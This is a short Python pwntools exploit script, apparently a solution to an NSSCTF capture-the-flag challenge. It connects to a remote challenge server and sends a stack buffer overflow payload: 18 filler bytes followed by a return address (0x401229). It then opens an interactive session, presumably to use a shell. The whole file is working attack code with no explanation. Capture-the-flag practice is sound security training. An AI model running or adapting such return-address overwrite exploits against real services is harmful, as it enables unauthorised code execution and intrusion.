from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn', '23071')

payload = flat(b'a' * (0x8 + 0xA), p64(0x401229))
p.send(payload)

p.interactive()